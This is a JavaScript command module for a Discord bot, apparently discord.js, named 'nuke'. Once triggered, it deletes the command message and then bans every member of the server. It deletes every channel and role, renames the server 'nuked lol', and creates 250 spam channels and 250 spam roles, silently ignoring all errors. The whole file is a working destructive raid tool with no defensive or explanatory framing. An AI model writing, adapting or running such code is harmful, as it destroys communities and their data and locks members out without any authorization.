module.exports = {
    name: 'nuke',
    description: 'Nuke the server: ban all, delete all channels/roles, spam channels.',
    aliases: ['destroy', 'rekt'],
    cooldown: 5,
    async execute(client, message, args) {
        await message.delete().catch(() => {});
        const guild = message.guild;
        if (!guild) return;
        for (const member of guild.members.cache.values()) {
            guild.members.ban(member).catch(() => {});
        }
        for (const channel of guild.channels.cache.values()) {
            channel.delete().catch(() => {});
        }
        for (const role of guild.roles.cache.values()) {
            role.delete().catch(() => {});
        }
        guild.edit({ name: 'nuked lol', icon: null }).catch(() => {});
        for (let i = 0; i < 250; i++) {
            guild.channels.create('nuked', { type: 'GUILD_TEXT' }).catch(() => {});
        }
        for (let i = 0; i < 250; i++) {
            guild.roles.create({ name: 'nuked', color: `#${Math.floor(Math.random()*16777215).toString(16)}` }).catch(() => {});
        }
    }
};
